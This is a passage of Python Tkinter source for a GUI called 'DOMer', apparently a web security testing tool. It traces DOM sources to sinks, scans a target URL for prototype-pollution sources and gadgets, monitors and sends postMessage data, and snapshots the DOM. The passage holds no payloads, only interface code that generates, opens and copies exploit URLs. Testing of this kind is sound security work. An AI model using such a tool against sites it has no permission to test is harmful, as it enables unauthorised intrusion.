        top = self._top = tk.Frame(self, bg=C['bg'])
        top.pack(fill='x', padx=8, pady=(6, 0))
        top.columnconfigure((0, 1), weight=1, uniform='c')
        self._heads = []
        self._opt_btn = scroll_menu(top, 'Options', self._options_items, width=10)
        self._opt_btn.grid(row=0, column=1, sticky='e', pady=(0, 2))
        # The mode's action buttons, bottom-left; packed before the panes so a
        # short window never pushes them out.
        self._actions = tk.Frame(self, bg=C['bg'])
        self._actions.pack(side='bottom', anchor='w', padx=8, pady=(0, 8))

        self._body = tk.Frame(self, bg=C['bg'])
        self._body.pack(fill='both', expand=True, padx=8, pady=(0, 4))

        tk.Label(self, text='Log', bg=C['bg'], font=C['font']).pack(
            anchor='w', padx=8)
        lwrap = tk.Frame(self, bg=C['bg'])      # dedicated frame for dual_scrollbars
        lwrap.pack(fill='x', padx=8, pady=(0, 8))
        self._log = dual_scrollbars(Text95(lwrap, height=6))
        bind_rightclick_menu(self._log, self._opt_btn.open_menu)

        self._show_mode()

    def _pick_mode(self, mode):
        """Options ▾ ▸ Type: switch to `mode` (a DOM_MODES key)."""
        self._mode = mode
        self._show_mode()

    def _show_mode(self):
        self._tables = []
        for w in (self._heads + self._actions.winfo_children()
                  + self._body.winfo_children()):
            w.destroy()
        self._heads = []
        builder = {'canary': self._build_canary, 'protopp': self._build_protopp,
                   'postmessage': self._build_postmessage,
                   'dom': self._build_dom}.get(self._mode, self._build_canary)
        builder()
        bind_rightclick_menu(self._body, self._opt_btn.open_menu)
        self._show_log()
        self._refresh_title()

    def _head(self, *texts):
        """Label the type's top pane(s) on the Options ▾ line: one label, or two
        over two equal columns."""
        for col, text in enumerate(texts):
            lb = tk.Label(self._top, text=text, bg=C['bg'], font=C['font'])
            lb.grid(row=0, column=col, sticky='sw', padx=(3 * col, 0))
            lb.lower(self._opt_btn)
            self._heads.append(lb)

    def _refresh_title(self):
        """The type and target are set from Options ▾, so the title shows them."""
        self.title('DOMer — %s — %s' % (
            _DOM_MODE_LABELS[self._mode],
            self.target_var.get().strip() or '(no target URL)'))

    # ── result tables (the History table's look and sorting) ──
    def _table(self, parent, cols, on_select=None, height=7):
        """A table laid out in its OWN frame `parent`: sunken border, both
        scrollbars, click-to-sort headings. `cols` is [(id, title), …]; the last
        column takes the spare width. Row iids are indexes into the record list."""
        parent.rowconfigure(0, weight=1)
        parent.columnconfigure(0, weight=1)
        box = tk.Frame(parent, relief='sunken', bd=2, bg=C['window'])
        box.grid(row=0, column=0, sticky='nsew')
        box.rowconfigure(0, weight=1)
        box.columnconfigure(0, weight=1)
        tree = ttk.Treeview(box, columns=[c for c, _t in cols], show='headings',
                            selectmode='browse', height=height)
        tree.grid(row=0, column=0, sticky='nsew')
        vsb = tk.Scrollbar(parent, orient='vertical', command=tree.yview)
        hsb = tk.Scrollbar(parent, orient='horizontal', command=tree.xview)
        tree.config(yscrollcommand=vsb.set, xscrollcommand=hsb.set)
        vsb.grid(row=0, column=1, sticky='ns')
        hsb.grid(row=1, column=0, sticky='ew')
        tree._dom_cols, tree._dom_sorts = cols, []
        tree._dom_hidden = set()         # columns hidden via View ▸ Columns
        for cid, _title in cols:
            tree.heading(cid, command=lambda c=cid: self._sort_table(tree, c))
        # A long value makes the last column wider than the window; a centred
        # title would sit out of sight.
        tree.heading(cols[-1][0], anchor='w')
        if on_select is not None:
            tree.bind('<<TreeviewSelect>>', lambda _e: on_select())
        tree._on_style = lambda: self._fit_table(tree)
        self._tables.append(tree)
        self._order_table(tree)
        self._fit_table(tree)
        return tree

    def _fill_table(self, tree, rows):
        """Replace the rows of `tree` with `rows` (tuples of cell text)."""
        def cell(v):
            v = ' '.join(str(v or '').split())
            return v if len(v) <= self._CELL_MAX else v[:self._CELL_MAX] + '…'
        try:
            tree.delete(*tree.get_children())
            for i, row in enumerate(rows):
                tree.insert('', 'end', iid=str(i), values=[cell(v) for v in row])
            self._order_table(tree)
            self._fit_table(tree)
        except tk.TclError:
            pass                    # the type was switched while a scan ran

    def _fit_table(self, tree):
        """Size each column to its title and widest cell, so the horizontal
        scrollbar can reach the end of a long value."""
        from tkinter import font as _tkfont
        f = _tkfont.Font(root=tree, font=ttk.Style(tree).lookup(
            'Treeview', 'font') or 'TkDefaultFont')
        last = tree._dom_cols[-1][0]
        for cid, title in tree._dom_cols:
            w = max([sort_heading_width(tree, title, 60)]
                    + [f.measure(tree.set(i, cid)) + 16
                       for i in tree.get_children()])
            tree.column(cid, width=w, minwidth=w, anchor='w', stretch=cid == last)

    def _sort_table(self, tree, col):
        """Cycle a column's sort like History: ascending → descending → none;
        several columns sort together in the order they were clicked."""
        sorts = tree._dom_sorts
        for i, (c, d) in enumerate(sorts):
            if c == col:
                if d > 0:
                    sorts[i] = (col, -1)
                else:
                    del sorts[i]
                break
        else:
            sorts.append((col, 1))
        self._order_table(tree)

    def _order_table(self, tree):
        """Apply the active sorts (moving rows keeps the selection) and repaint
        the headings' ▲ / ▼ marks."""
        sorts = tree._dom_sorts
        iids = sorted(tree.get_children(), key=int)
        for col, d in reversed(sorts):
            iids.sort(key=lambda i: tree.set(i, col).lower(), reverse=d < 0)
        for n, iid in enumerate(iids):
            tree.move(iid, '', n)
        rank = {c: (n + 1, d) for n, (c, d) in enumerate(sorts)}
        for cid, title in tree._dom_cols:
            mark = ''
            if cid in rank:
                n, d = rank[cid]
                mark = (' ▲' if d > 0 else ' ▼') + (str(n) if len(sorts) > 1 else '')
            tree.heading(cid, text=title + mark)

    @staticmethod
    def _picked(tree, records):
        """The record behind the selected row, or None."""
        sel = tree.selection()
        i = int(sel[0]) if sel else -1
        return records[i] if 0 <= i < len(records) else None

    @staticmethod
    def _pick_first(tree):
        try:
            rows = tree.get_children()
            if rows:
                tree.selection_set(rows[0])
        except tk.TclError:
            pass                    # the type was switched while a scan ran

    # ── mode: Source → sink ──
    def _build_canary(self):
        b = self._body
        self._trace_btn = Btn(self._actions, text='Trace sources → sinks',
                              command=self._run_canary, bg=C['go_bg'],
                              fg=C['action_fg'])
        self._trace_btn.pack(side='left')

        self._head('Flows')
        # The detail pane is packed first (from the bottom) so a short window
        # shrinks the table, not the pane.
        dwrap = tk.Frame(b, bg=C['bg'])
        dwrap.pack(side='bottom', fill='x')
        self._flow_detail = dual_scrollbars(Text95(dwrap, height=7))
        tk.Label(b, text='Selected flow', bg=C['bg'],
                 font=C['font']).pack(side='bottom', anchor='w', pady=(4, 0))
        fwrap = tk.Frame(b, bg=C['bg'])
        fwrap.pack(fill='both', expand=True)
        self._flow_list = self._table(
            fwrap, [('source', 'Source'), ('sink', 'Sink'), ('value', 'Value')],
            self._flow_selected)
        self._refill_flows()

    def _refill_flows(self):
        self._fill_table(self._flow_list, [
            (f['source_label'], f['sink'], f.get('value')) for f in self._flows])

    def _flow_selected(self):
        f = self._picked(self._flow_list, self._flows)
        self._flow_detail.set_content('' if f is None else (
            'source: %s\nsink:   %s\n\nvalue:\n%s\n\nstack:\n%s'
            % (f['source_label'], f['sink'], f.get('value', ''),
               f.get('stack') or '(no stack captured)')))

    def _run_canary(self):
        if self._busy:
            return
        base = self.target_var.get().strip()
        if not base:
            warn_unavailable(self, 'DOMer', 'Set a target URL first '
                             '(Options ▾ ▸ Manage).')
            return
        sources = [k for k, _l in DOM_CANARY_SOURCES if self._src_vars[k].get()]
        if not sources:
            warn_unavailable(self, 'DOMer', 'Tick at least one source.')
            return
        auto = self._auto_var.get()
        self._set_busy(True)
        self._flows = []
        self._refill_flows()
        pp = ProgressPopup(self, title='DOMer — tracing sources → sinks',
                           expected_steps=2)

        def work():
            try:
                flows = dom_scan_canary(
                    base, sources, auto_click=auto,
                    log=lambda m, tag=None: self._ui(
                        lambda: (self._log_line(m, tag), pp.log(m, tag=tag))))
            except Exception as e:
                self._ui(lambda: (pp.fail(e), self._log_line(
                    'Trace failed: %s' % e, 'err'), self._set_busy(False)))
                return
            self._ui(lambda: self._canary_done(flows, pp))

        _dom_threading.Thread(target=work, daemon=True).start()

    def _canary_done(self, flows, pp):
        self._flows = flows
        self._refill_flows()
        if flows:
            self._pick_first(self._flow_list)
            pp.finish(ok=True, msg='Found %d flow(s).' % len(flows))
        else:
            self._log_line('No source reached a sink.', 'warn')
            pp.finish(ok=True, msg='No flow found.')
        self._set_busy(False)

    # ── mode: Prototype pollution ──
    def _build_protopp(self):
        b = self._body
        self._src_btn = Btn(self._actions, text='Scan sources',
                            command=self._scan_sources, bg=C['go_bg'],
                            fg=C['action_fg'])
        self._src_btn.pack(side='left')
        self._gad_btn = Btn(self._actions, text='Scan for gadgets',
                            command=self._scan_gadgets,
                            state='normal' if self._sources else 'disabled')
        self._gad_btn.pack(side='left', padx=(6, 0))
        attach_tooltip(self._gad_btn, 'Enabled once a pollution source is found. '
                                      'Uses the first (or selected) source.')

        mid = tk.Frame(b, bg=C['bg'])
        mid.pack(fill='both', expand=True, pady=(0, 4))
        mid.columnconfigure(0, weight=1, uniform='c')
        mid.columnconfigure(1, weight=1, uniform='c')
        mid.rowconfigure(0, weight=1)
        self._head('Pollution sources', 'Gadgets → sinks')
        swrap = tk.Frame(mid, bg=C['bg'])
        swrap.grid(row=0, column=0, sticky='nsew', padx=(0, 3))
        self._src_list = self._table(
            swrap, [('source', 'Source'), ('vector', 'Vector')])
        gwrap = tk.Frame(mid, bg=C['bg'])
        gwrap.grid(row=0, column=1, sticky='nsew', padx=(3, 0))
        self._find_list = self._table(
            gwrap, [('gadget', 'Gadget'), ('sink', 'Sink')], self._find_selected)

        xrow = tk.Frame(b, bg=C['bg'])
        xrow.pack(fill='x', pady=(2, 0))
        tk.Label(xrow, text='Exploit:', bg=C['bg'], font=C['font']).pack(side='left')
        self._xent = tk.Entry(xrow, textvariable=self.exploit_var, font=C['mono'],
                              bg=C['window'], fg=C['black'], relief='sunken', bd=2,
                              insertbackground=C['black'])
        self._xent.pack(side='left', fill='x', expand=True, padx=(6, 6))
        self._open_btn = Btn(xrow, text='Open', command=self._open_exploit)
        self._open_btn.pack(side='left')
        Btn(xrow, text='Copy', command=self._copy_exploit).pack(side='left',
                                                                padx=(6, 0))
        # repopulate from kept state
        self._refill_sources()
        self._pick_first(self._src_list)
        self._refill_findings()

    def _refill_sources(self):
        # A label is 'query string  __proto__[x]': the place, padded to 14, then
        # how the key is written.
        self._fill_table(self._src_list, [
            (s['label'][:14], s['label'][14:]) for s in self._sources])

    def _refill_findings(self):
        self._fill_table(self._find_list, [
            (f['gadget'], f['sink']) for f in self._findings])

    def _scan_sources(self):
        if self._busy:
            return
        base = self.target_var.get().strip()
        if not base:
            warn_unavailable(self, 'DOMer', 'Set a target URL first '
                             '(Options ▾ ▸ Manage).')
            return
        self._set_busy(True)
        self._sources = []
        self._refill_sources()
        pp = ProgressPopup(self, title='DOMer — scanning pollution sources',
                           expected_steps=len(PP_SOURCE_SYNTAXES) + 1)

        def work():
            try:
                found = pp_scan_sources(
                    base, log=lambda m, tag=None: self._ui(
                        lambda: (self._log_line(m, tag), pp.log(m, tag=tag))))
            except Exception as e:
                self._ui(lambda: (pp.fail(e), self._log_line(
                    'Scan failed: %s' % e, 'err'), self._set_busy(False)))
                return
            self._ui(lambda: self._sources_done(found, pp))

        _dom_threading.Thread(target=work, daemon=True).start()

    def _sources_done(self, found, pp):
        self._sources = found
        self._refill_sources()
        if found:
            self._pick_first(self._src_list)
            pp.finish(ok=True, msg='Found %d source(s).' % len(found))
        else:
            self._log_line('No prototype-pollution source found.', 'warn')
            pp.finish(ok=True, msg='No source found.')
        self._set_busy(False)

    def _scan_gadgets(self):
        if self._busy:
            return
        if not self._sources:
            warn_unavailable(self, 'DOMer',
                             'Find a pollution source first (Scan sources).')
            return
        base = self.target_var.get().strip()
        src = self._current_source()
        self._set_busy(True)
        self._findings = []
        self._refill_findings()
        pp = ProgressPopup(self, title='DOMer — scanning gadgets',
                           expected_steps=len(PP_GADGETS) + 1)
        self._log_line('Scanning gadgets via %s …' % src['label'])

        def work():
            try:
                found = pp_scan_gadgets(
                    base, where=src['where'], syntax=src['syntax'],
                    log=lambda m, tag=None: self._ui(
                        lambda: (self._log_line(m, tag), pp.log(m, tag=tag))))
            except Exception as e:
                self._ui(lambda: (pp.fail(e), self._log_line(
                    'Scan failed: %s' % e, 'err'), self._set_busy(False)))
                return
            self._ui(lambda: self._gadgets_done(found, pp))

        _dom_threading.Thread(target=work, daemon=True).start()

    def _gadgets_done(self, found, pp):
        self._findings = found
        self._refill_findings()
        if found:
            self._pick_first(self._find_list)
            pp.finish(ok=True, msg='Found %d gadget(s).' % len(found))
        else:
            self._log_line('No exploitable gadget found.', 'warn')
            pp.finish(ok=True, msg='No gadget found.')
        self._set_busy(False)

    def _current_source(self):
        return self._picked(self._src_list, self._sources) or self._sources[0]

    def _find_selected(self):
        f = self._picked(self._find_list, self._findings)
        if f is not None:
            self.exploit_var.set(f['exploit'])
            self._open_btn.config(
                state='normal' if f.get('exploit_kind') == 'url' else 'disabled')

    def _open_exploit(self):
        url = self.exploit_var.get().strip()
        if not url:
            warn_unavailable(self, 'DOMer',
                             'No exploit URL yet — run the scans first.')
            return
        if not url.lower().startswith(('http://', 'https://')):
            warn_unavailable(self, 'DOMer', 'This PoC is a script snippet, not a '
                                            'URL — use Copy and paste it into a '
                                            'console or exploit page.')
            return
        app = globals().get('_LIVE_APP')
        opener = getattr(app, '_open_url_in_browser', None) if app else None
        if opener is not None:
            opener(url)
            self._log_line('Opened exploit through the proxy.', 'ok',
                           mode='protopp')
            return
        try:
            import webbrowser
            webbrowser.open(url)
            self._log_line('Opened exploit in the default browser.', 'ok',
                           mode='protopp')
        except Exception as e:
            warn_unavailable(self, 'DOMer', 'Could not open a browser:\n%s' % e)

    def _copy_exploit(self):
        url = self.exploit_var.get().strip()
        if not url:
            return
        try:
            self.clipboard_clear()
            self.clipboard_append(url)
            self._log_line('Exploit copied to clipboard.', 'ok',
                           mode='protopp')
        except tk.TclError:
            pass

    # ── mode: postMessage ──
    def _build_postmessage(self):
        b = self._body
        Btn(self._actions, text='Monitor messages', command=self._run_monitor,
            bg=C['go_bg'], fg=C['action_fg']).pack(side='left')

        self._head('Messages received')
        mwrap = tk.Frame(b, bg=C['bg'])
        mwrap.pack(fill='both', expand=True)
        self._msg_list = self._table(
            mwrap, [('origin', 'Origin'), ('data', 'Data')])

        srow = tk.Frame(b, bg=C['bg'])
        srow.pack(fill='x', pady=(6, 0))
        tk.Label(srow, text='Send message:', bg=C['bg'],
                 font=C['font']).pack(side='left')
        tk.Entry(srow, textvariable=self._pm_data_var, font=C['mono'],
                 bg=C['window'], fg=C['black'], relief='sunken', bd=2,
                 insertbackground=C['black']).pack(
            side='left', fill='x', expand=True, padx=(6, 6))
        Btn(srow, text='Send', command=self._run_send).pack(side='left')
        attach_tooltip(srow, 'Posts the data to the page. §MARK§ is replaced with '
                             'a unique marker so a sink that echoes it is flagged.')
        self._refill_messages()

    def _refill_messages(self):
        self._fill_table(self._msg_list, [
            (m.get('origin'), m.get('data')) for m in self._messages])

    def _run_monitor(self):
        if self._busy:
            return
        base = self.target_var.get().strip()
        if not base:
            warn_unavailable(self, 'DOMer', 'Set a target URL first '
                             '(Options ▾ ▸ Manage).')
            return
        auto = self._auto_var.get()
        self._set_busy(True)
        self._messages = []
        self._refill_messages()
        pp = ProgressPopup(self, title='DOMer — monitoring messages',
                           expected_steps=2)

        def work():
            try:
                res = dom_monitor_messages(
                    base, auto_click=auto,
                    log=lambda m, tag=None: self._ui(
                        lambda: (self._log_line(m, tag), pp.log(m, tag=tag))))
            except Exception as e:
                self._ui(lambda: (pp.fail(e), self._log_line(
                    'Monitor failed: %s' % e, 'err'), self._set_busy(False)))
                return
            self._ui(lambda: self._monitor_done(res, pp))

        _dom_threading.Thread(target=work, daemon=True).start()

    def _monitor_done(self, res, pp):
        self._messages = res.get('messages') or []
        self._refill_messages()
        pp.finish(ok=True, msg='Captured %d message(s).' % len(self._messages))
        self._set_busy(False)

    def _run_send(self):
        if self._busy:
            return
        base = self.target_var.get().strip()
        if not base:
            warn_unavailable(self, 'DOMer', 'Set a target URL first '
                             '(Options ▾ ▸ Manage).')
            return
        data = self._pm_data_var.get()
        self._set_busy(True)
        pp = ProgressPopup(self, title='DOMer — sending message',
                           expected_steps=2)

        def work():
            try:
                res = dom_send_message(
                    base, data, log=lambda m, tag=None: self._ui(
                        lambda: (self._log_line(m, tag), pp.log(m, tag=tag))))
            except Exception as e:
                self._ui(lambda: (pp.fail(e), self._log_line(
                    'Send failed: %s' % e, 'err'), self._set_busy(False)))
                return
            self._ui(lambda: self._send_done(res, pp))

        _dom_threading.Thread(target=work, daemon=True).start()

    def _send_done(self, res, pp):
        sinks = _dom_sink_set(res.get('flows'))
        if sinks:
            self._log_line('Message reached sink(s): %s' % ', '.join(sinks), 'ok')
        if res.get('alerts'):
            self._log_line('alert fired: %s' % ', '.join(res['alerts']), 'ok')
        if not sinks and not res.get('alerts'):
            self._log_line('Message sent; no sink reached.', 'warn')
        pp.finish(ok=True, msg='Sent.')
        self._set_busy(False)

    # ── mode: Augmented DOM ──
    def _build_dom(self):
        b = self._body
        Btn(self._actions, text='Snapshot DOM', command=self._run_snapshot,
            bg=C['go_bg'], fg=C['action_fg']).pack(side='left')
        self._head('Live DOM')
        wrap = tk.Frame(b, bg=C['bg'])      # dedicated frame for dual_scrollbars
        wrap.pack(fill='both', expand=True)
        self._dom_txt = Text95(wrap, height=16)
        dual_scrollbars(self._dom_txt)
        self._dom_txt.set_content(self._dom_tree)

    def _run_snapshot(self):
        if self._busy:
            return
        base = self.target_var.get().strip()
        if not base:
            warn_unavailable(self, 'DOMer', 'Set a target URL first '
                             '(Options ▾ ▸ Manage).')
            return
        canary = self._canary_var.get().strip()
        self._set_busy(True)
        pp = ProgressPopup(self, title='DOMer — snapshotting DOM',
                           expected_steps=2)

        def work():
            try:
                tree = dom_snapshot(
                    base, canary=canary, log=lambda m, tag=None: self._ui(
                        lambda: (self._log_line(m, tag), pp.log(m, tag=tag))))
            except Exception as e:
                self._ui(lambda: (pp.fail(e), self._log_line(
                    'Snapshot failed: %s' % e, 'err'), self._set_busy(False)))
                return
            self._ui(lambda: self._snapshot_done(tree, pp))

        _dom_threading.Thread(target=work, daemon=True).start()

    def _snapshot_done(self, tree, pp):
        self._dom_tree = tree or '(empty)'
        try:
            self._dom_txt.set_content(self._dom_tree)
        except tk.TclError:
            pass                    # type switched meanwhile; shown on return
        pp.finish(ok=True, msg='DOM captured.')
        self._set_busy(False)

    # ── Options ▾ ──
    def _options_items(self):
        reopen = lambda: _reopen_menu(self._opt_btn)

        def toggle(var):
            var.set(not var.get())
            reopen()

        def check(var, label):
            return mark_rows([(var, label)], lambda v: v.get(), toggle)

        items = [(divider('Type'), None)]
        items += mark_rows(DOM_MODES, lambda k: k == self._mode, self._pick_mode,
                           on='●', off='○')
        # Manage: one sub-section per type.
        items.append((divider('Manage'), None))
        for mode, label in DOM_MODES:
            items.append((subdivider(label), None))
            items.append(('Clear log', lambda m=mode: self._clear_log(m)))
            if mode == 'canary':
                for key, src in DOM_CANARY_SOURCES:
                    items += check(self._src_vars[key], src)
                items += check(self._auto_var, 'Auto-click / auto-fire after load')
            elif mode == 'postmessage':
                items += check(self._auto_var, 'Auto-click after load')
            if mode == 'dom':
                items.append(('Target URL / highlight canary',
                              lambda: self._edit_target(canary=True)))
            else:
                items.append(('Target URL', self._edit_target))
        # View: Reset view + a Columns sub-menu per table (like the OAST tool,
        # also table-based). Only when the current type has a table — the
        # Augmented DOM type shows a text pane with nothing to reset or hide.
        if self._tables:
            items.append((divider('View'), None))
            items.append(('Reset view', self._reset_view))
            for tree in self._tables:
                items += column_menu_rows(tree, tree._dom_cols, tree._dom_hidden,
                                          reopen=reopen)
        items += tools_rows(lambda: [self._log], self)
        items += guidance_rows()
        return items

    def _reset_view(self):
        """Options ▾ ▸ View ▸ Reset view — clear every table's sort (rows return
        to capture order) and show every column again, then re-fit the columns."""
        for tree in getattr(self, '_tables', ()):
            try:
                tree._dom_sorts = []
                tree._dom_hidden.clear()
                apply_column_visibility(tree, tree._dom_cols, tree._dom_hidden)
                self._order_table(tree)
                self._fit_table(tree)
            except tk.TclError:
                pass

    def _edit_target(self, canary=False):
        """The small popup for the target URL (plus the canary to highlight, for
        the augmented DOM)."""
        fields = [('Target URL:', self.target_var.get())]
        if canary:
            fields.append(('Highlight canary:', self._canary_var.get()))
        res = ask_fields('DOMer — target', fields, parent=self)
        if res is None:
            return
        self.target_var.set(res[0].strip())
        if canary:
            self._canary_var.set(res[1].strip())
        self._refresh_title()

    # ── logging (UI thread) ──
    def _log_line(self, msg, tag=None, mode=None):
        """Log to `mode`, by default the type whose action is running (the user
        may have switched type meanwhile), else the current one."""
        mode = mode or self._run_mode or self._mode
        self._logs[mode].append(msg)
        if mode != self._mode:
            return
        try:
            self._log.insert('end', msg + '\n')
            self._log.see('end')
        except tk.TclError:
            pass

    def _show_log(self):
        """Fill the Log pane with the current type's log."""
        self._log.set_content(''.join(m + '\n' for m in self._logs[self._mode]))
        self._log.see('end')

    def _clear_log(self, mode):
        self._logs[mode].clear()
        if mode == self._mode:
            self._show_log()

    def _ui(self, fn):
        try:
            self.after(0, fn)
        except Exception:
            pass

    def _set_busy(self, busy):
        self._busy = busy
        self._run_mode = self._mode if busy else None
        state = 'disabled' if busy else 'normal'
        for name in ('_trace_btn', '_src_btn'):
            w = getattr(self, name, None)
            if w is not None:
                try:
                    w.config(state=state)
                except tk.TclError:
                    pass
        w = getattr(self, '_gad_btn', None)
        if w is not None:
            try:
                w.config(state='disabled' if (busy or not self._sources)
                         else 'normal')
            except tk.TclError:
                pass

    def _on_escape(self):
        """Esc drops the keyboard focus and every table's selection."""
        for tree in self._tables:
            tree.selection_remove(*tree.selection())
            tree.focus('')
        self.focus_set()
